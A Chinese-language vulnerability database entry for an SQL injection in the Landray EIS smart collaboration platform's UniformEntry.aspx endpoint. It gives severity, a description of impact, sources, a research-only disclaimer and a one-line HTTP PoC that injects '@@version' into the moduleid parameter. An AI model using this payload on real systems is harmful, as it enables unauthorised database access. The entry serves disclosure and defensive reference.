---
title: 蓝凌EIS智慧协同平台 /third/DingTalk/Pages/UniformEntry.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2023-09-11'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/02a20e46-cd2a-4e39-9826-bf4aa7bab5ce
biupoc_url: https://poc.biu.life/ti/ctdBZx5ViWVqCzvoOxU1aLhhdonABNCQtKMKgfhHPybUB6Ngciek8ObED3wvVBPfU_y0eSVOkLz0UTamQARbslleB4sOu2FPYJjJkYquLdGUjzvPQ7xSTlPxAqPvFLBCgZuNHkPfmDQJSSMtS8g
references:
- https://stack.chaitin.com/vuldb/detail/02a20e46-cd2a-4e39-9826-bf4aa7bab5ce
---

# 蓝凌EIS智慧协同平台 /third/DingTalk/Pages/UniformEntry.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ctdBZx5ViWVqCzvoOxU1aLhhdonABNCQtKMKgfhHPybUB6Ngciek8ObED3wvVBPfU_y0eSVOkLz0UTamQARbslleB4sOu2FPYJjJkYquLdGUjzvPQ7xSTlPxAqPvFLBCgZuNHkPfmDQJSSMtS8g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2023-09-11
- **PoC 状态**：Public

## 描述

攻击者可以在易受攻击的系统上执行任意 SQL 语句。根据正在使用的后端数据库， SQL 注入漏洞会导致攻击者访问不同级别的数据/系统。在某些情况下，可以读入或写出文件，或者在底层操作系统上执行 shell 命令。

## PoC

```http
GET /third/DingTalk/Pages/UniformEntry.aspx?moduleid=1%20and%201=@@version--+ HTTP/1.1
```

独立文件：[`pocs/2023/2023_蓝凌eis智慧协同平台-third-dingtalk-pages-uniformentry-aspx-sql注入漏洞.http`](../../pocs/2023/2023_蓝凌eis智慧协同平台-third-dingtalk-pages-uniformentry-aspx-sql注入漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/02a20e46-cd2a-4e39-9826-bf4aa7bab5ce
